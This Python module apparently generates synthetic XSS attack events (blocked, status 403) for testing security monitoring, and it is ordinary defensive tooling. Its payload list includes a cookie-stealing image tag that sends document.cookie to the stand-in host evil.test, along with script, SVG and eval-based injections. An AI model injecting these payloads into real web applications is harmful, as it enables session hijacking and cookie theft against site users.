import random
import uuid
from datetime import datetime, timezone

XSS_PAYLOADS = [
    '<script>alert("xss")</script>',
    '<img src=x onerror=fetch("https://evil.test/?c="+document.cookie)>',
    '"><svg onload=alert(document.domain)>',
    "javascript:eval(atob('YWxlcnQoMSk='))",
    '<body onpageshow=alert(1)>',
]

XSS_ENDPOINTS = [
    "/search?q=",
    "/api/v1/comments",
    "/profile/bio",
    "/support/ticket",
]


def generate_xss_event(source_ip: str, geo: dict | None = None) -> dict:
    payload = random.choice(XSS_PAYLOADS)
    endpoint = random.choice(XSS_ENDPOINTS)
    severity = "HIGH" if "cookie" in payload or "eval" in payload else "MEDIUM"

    event = {
        "event_id": str(uuid.uuid4()),
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "source_ip": source_ip,
        "target_endpoint": endpoint,
        "target_port": 443,
        "attack_type": "XSS",
        "severity": severity,
        "payload_snippet": payload,
        "http_method": "POST" if "comments" in endpoint or "bio" in endpoint else "GET",
        "status_code": 403,
    }
    if geo:
        event["geo"] = geo
    return event
